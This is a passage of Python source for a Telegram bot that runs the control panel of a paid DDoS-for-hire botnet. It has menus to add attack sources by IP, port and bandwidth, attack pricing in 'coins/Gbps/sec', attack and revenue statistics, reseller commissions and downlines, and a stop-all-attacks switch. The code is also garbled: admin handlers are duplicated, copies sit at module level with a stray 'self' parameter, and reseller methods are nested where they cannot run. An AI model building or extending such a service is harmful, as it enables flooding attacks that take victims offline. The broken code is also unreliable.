            [InlineKeyboardButton("🔙 Back", callback_data="menu_sources")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "➕ *ADD ATTACK SOURCE*\n\n"
            "Send source details in this format:\n\n"
            "`add_source IP PORT BANDWIDTH_GBPS`\n\n"
            "*Example:*\n"
            "`add_source 10.0.0.1 5555 100`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def remove_source_prompt(self, query):
        """Prompt for removing source"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_sources")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "❌ *REMOVE ATTACK SOURCE*\n\n"
            "Send the source ID to remove.\n\n"
            "Format: `remove_source SOURCE_ID`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def source_stats(self, query):
        """Show source statistics"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_sources")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📊 *SOURCE STATISTICS*\n\n"
            "Send source ID to see stats:\n\n"
            "`sourcestats SOURCE_ID`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_list_users(self, query):
        """List all users (admin)"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch users from API
        try:
            response = requests.get(f"{API_BASE_URL}/admin/users")
            if response.status_code == 200:
                users = response.json().get("users", [])
                if users:
                    users_text = "👥 *ALL USERS*\n\n"
                    for u in users[:20]:
                        status_emoji = "🔴" if u.get('is_banned') else "🟢"
                        users_text += (
                            f"{status_emoji} *{u.get('username', 'Unknown')}* (ID: {u.get('id')})\n"
                            f"   Balance: {u.get('balance', 0)} coins\n"
                            f"   Role: {'Admin' if u.get('is_admin') else 'User'}\n"
                            f"   Joined: {u.get('created_at', '')[:10] if u.get('created_at') else 'Unknown'}\n\n"
                        )
                else:
                    users_text = "📭 No users found"
            else:
                users_text = "❌ Failed to fetch users"
        except:
            users_text = "❌ API connection failed"
        
        await query.edit_message_text(
            users_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_broadcast_prompt(self, query):
        """Prompt for broadcast message"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📢 *BROADCAST MESSAGE*\n\n"
            "Send your broadcast message.\n\n"
            "Format: `broadcast TITLE | MESSAGE`\n\n"
            "*Example:*\n"
            "`broadcast System Update | Server maintenance in 1 hour`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_show_stats(self, query):
        """Show admin statistics"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch admin stats
        try:
            response = requests.get(f"{API_BASE_URL}/admin/stats")
            if response.status_code == 200:
                stats = response.json()
                stats_text = (
                    "📊 *ADMIN STATISTICS*\n\n"
                    f"👥 *Total Users:* {stats.get('total_users', 0)}\n"
                    f"🔑 *Total API Keys:* {stats.get('total_api_keys', 0)}\n"
                    f"⚔️ *Total Attacks:* {stats.get('total_attacks', 0)}\n"
                    f"🌐 *Total Sources:* {stats.get('total_sources', 0)}\n"
                    f"💰 *Total Revenue:* {stats.get('total_revenue_coins', 0)} coins\n"
                    f"🟢 *Active Sources:* {stats.get('active_sources', 0)}\n"
                    f"🎯 *Active Attacks:* {stats.get('active_attacks', 0)}"
                )
            else:
                stats_text = "❌ Failed to fetch stats"
        except:
            stats_text = "❌ API connection failed"
        
        await query.edit_message_text(
            stats_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_show_logs(self, query):
        """Show system logs"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📜 *SYSTEM LOGS*\n\n"
            "Logs are stored in botnet.log file.\n\n"
            "Use: `tail -f botnet.log` on server",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_backup(self, query):
        """Create database backup"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        try:
            response = requests.get(f"{API_BASE_URL}/admin/backup")
            if response.status_code == 200:
                await query.edit_message_text(
                    "✅ *BACKUP CREATED*\n\nDatabase backup has been created.",
                    reply_markup=reply_markup,
                    parse_mode="Markdown"
                )
            else:
                await query.edit_message_text("❌ Backup failed", reply_markup=reply_markup)
        except:
            await query.edit_message_text("❌ Backup failed", reply_markup=reply_markup)
    
    async def admin_config(self, query):
        """Show system config"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "⚙️ *SYSTEM CONFIGURATION*\n\n"
            "Current settings:\n"
            "• Min Bandwidth: 3 Gbps\n"
            "• Max Bandwidth: 7 Gbps\n"
            "• Min PPS: 1,000,000\n"
            "• Default Threads: 12\n"
            "• Attack Cost: 10 coins/Gbps/sec\n\n"
            "To modify, edit config.py",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def emergency_stop(self, query):
        """Emergency stop - stops all attacks"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("✅ CONFIRM", callback_data="confirm_emergency_stop")],
            [InlineKeyboardButton("❌ Cancel", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "⚠️ *EMERGENCY STOP*\n\n"
            "This will STOP ALL ongoing attacks!\n\n"
            "Are you sure?",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def confirm_emergency_stop(self, query):
        """Confirm emergency stop"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        try:
            response = requests.post(f"{API_BASE_URL}/admin/emergency_stop")
            if response.status_code == 200:
                await query.edit_message_text(
                    "🛑 *EMERGENCY STOP EXECUTED*\n\nAll attacks have been stopped.",
                    reply_markup=reply_markup,
                    parse_mode="Markdown"
                )
            else:
                await query.edit_message_text("❌ Failed to stop attacks", reply_markup=reply_markup)
        except:
            await query.edit_message_text("❌ Failed to stop attacks", reply_markup=reply_markup)
    
    async def reload_config(self, query):
        """Reload configuration"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔄 *CONFIG RELOADED*\n\nConfiguration has been reloaded.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def rotate_key_prompt(self, query):
        """Prompt for key rotation"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_security")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔄 *ROTATE API KEY*\n\n"
            "Send the API key to rotate.\n\n"
            "Format: `rotate YOUR_API_KEY_HERE`\n\n"
            "This will generate a new key and revoke the old one.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_ip_whitelist(self, query):
        """Show IP whitelist"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_security")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📋 *IP WHITELIST*\n\n"
            "Send 'whitelist' to see your whitelisted IPs.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def add_ip_prompt(self, query):
        """Prompt for adding IP"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_security")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "➕ *ADD IP TO WHITELIST*\n\n"
            "Send IP address to whitelist.\n\n"
            "Format: `addip 1.2.3.4`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )

    async def remove_ip_prompt(self, query):
        """Prompt for removing IP"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_security")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "❌ *REMOVE IP FROM WHITELIST*\n\n"
            "Send IP address to remove.\n\n"
            "Format: `removeip 1.2.3.4`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def reseller_stats(self, query):
        """Show reseller stats"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_reseller")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📊 *RESELLER STATISTICS*\n\n"
            "Send 'resellerstats' to see your stats.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def admin_list_users(self, query):
        """List all users (admin)"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
    
        keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
        reply_markup = InlineKeyboardMarkup(keyboard)
    
        try:
            response = requests.get(f"{API_BASE_URL}/admin/users")
            if response.status_code == 200:
                users = response.json().get("users", [])
                if users:
                    users_text = "👥 *ALL USERS*\n\n"
                    for u in users[:20]:
                        status_emoji = "🔴" if u.get('is_banned') else "🟢"
                        users_text += (
                            f"{status_emoji} *{u.get('username', 'Unknown')}* (ID: {u.get('id')})\n"
                            f"   Balance: {u.get('balance', 0)} coins\n"
                            f"   Role: {'Admin' if u.get('is_admin') else 'User'}\n"
                            f"   Joined: {u.get('created_at', '')[:10] if u.get('created_at') else 'Unknown'}\n\n"
                        )
                else:
                    users_text = "📭 No users found"
            else:
                users_text = "❌ Failed to fetch users"
        except:
            users_text = "❌ API connection failed"
    
        await query.edit_message_text(users_text, reply_markup=reply_markup, parse_mode="Markdown")


async def admin_broadcast_prompt(self, query):
    """Prompt for broadcast message"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "📢 *BROADCAST MESSAGE*\n\n"
        "Send your broadcast message.\n\n"
        "Format: `broadcast TITLE | MESSAGE`\n\n"
        "*Example:*\n"
        "`broadcast System Update | Server maintenance in 1 hour`",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def admin_show_stats(self, query):
    """Show admin statistics"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    try:
        response = requests.get(f"{API_BASE_URL}/admin/stats")
        if response.status_code == 200:
            stats = response.json()
            stats_text = (
                "📊 *ADMIN STATISTICS*\n\n"
                f"👥 *Total Users:* {stats.get('total_users', 0)}\n"
                f"🔑 *Total API Keys:* {stats.get('total_api_keys', 0)}\n"
                f"⚔️ *Total Attacks:* {stats.get('total_attacks', 0)}\n"
                f"🌐 *Total Sources:* {stats.get('total_sources', 0)}\n"
                f"💰 *Total Revenue:* {stats.get('total_revenue_coins', 0)} coins\n"
                f"🟢 *Active Sources:* {stats.get('active_sources', 0)}\n"
                f"🎯 *Active Attacks:* {stats.get('active_attacks', 0)}"
            )
        else:
            stats_text = "❌ Failed to fetch stats"
    except:
        stats_text = "❌ API connection failed"
    
    await query.edit_message_text(stats_text, reply_markup=reply_markup, parse_mode="Markdown")


async def admin_show_logs(self, query):
    """Show system logs"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "📜 *SYSTEM LOGS*\n\n"
        "Logs are stored in botnet.log file.\n\n"
        "Use: `tail -f botnet.log` on server",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def admin_backup(self, query):
    """Create database backup"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    try:
        response = requests.get(f"{API_BASE_URL}/admin/backup")
        if response.status_code == 200:
            await query.edit_message_text("✅ *BACKUP CREATED*\n\nDatabase backup has been created.", reply_markup=reply_markup, parse_mode="Markdown")
        else:
            await query.edit_message_text("❌ Backup failed", reply_markup=reply_markup)
    except:
        await query.edit_message_text("❌ Backup failed", reply_markup=reply_markup)


async def admin_config(self, query):
    """Show system config"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "⚙️ *SYSTEM CONFIGURATION*\n\n"
        "Current settings:\n"
        "• Min Bandwidth: 3 Gbps\n"
        "• Max Bandwidth: 7 Gbps\n"
        "• Min PPS: 1,000,000\n"
        "• Default Threads: 12\n"
        "• Attack Cost: 10 coins/Gbps/sec\n\n"
        "To modify, edit config.py",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def emergency_stop(self, query):
    """Emergency stop - stops all attacks"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [
        [InlineKeyboardButton("✅ CONFIRM", callback_data="confirm_emergency_stop")],
        [InlineKeyboardButton("❌ Cancel", callback_data="menu_admin")]
    ]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text(
        "⚠️ *EMERGENCY STOP*\n\nThis will STOP ALL ongoing attacks!\n\nAre you sure?",
        reply_markup=reply_markup,
        parse_mode="Markdown"
    )


async def confirm_emergency_stop(self, query):
    """Confirm emergency stop"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    try:
        response = requests.post(f"{API_BASE_URL}/admin/emergency_stop")
        if response.status_code == 200:
            await query.edit_message_text("🛑 *EMERGENCY STOP EXECUTED*\n\nAll attacks have been stopped.", reply_markup=reply_markup, parse_mode="Markdown")
        else:
            await query.edit_message_text("❌ Failed to stop attacks", reply_markup=reply_markup)
    except:
        await query.edit_message_text("❌ Failed to stop attacks", reply_markup=reply_markup)


async def reload_config(self, query):
    """Reload configuration"""
    if query.from_user.id not in ADMIN_IDS:
        await query.edit_message_text("❌ Admin access required")
        return
    
    keyboard = [[InlineKeyboardButton("🔙 Back", callback_data="menu_admin")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    await query.edit_message_text("🔄 *CONFIG RELOADED*\n\nConfiguration has been reloaded.", reply_markup=reply_markup, parse_mode="Markdown")

    async def reseller_keys(self, query):
        """Show reseller keys"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_reseller")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔑 *RESELLER KEYS*\n\n"
            "Send 'resellerkeys' to see keys from downline users.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def reseller_commission(self, query):
        """Show commission report"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_reseller")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "💰 *COMMISSION REPORT*\n\n"
            "Send 'commission week/month/year' to see report.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def reseller_downline(self, query):
        """Show downline users"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_reseller")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "👥 *DOWNLINE USERS*\n\n"
            "Send 'downline' to see your referred users.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )

async def main():
    bot = TelegramBot()
    await bot.start()
    
    # Keep running
    while True:
        await asyncio.sleep(1)

if __name__ == "__main__":
    asyncio.run(main())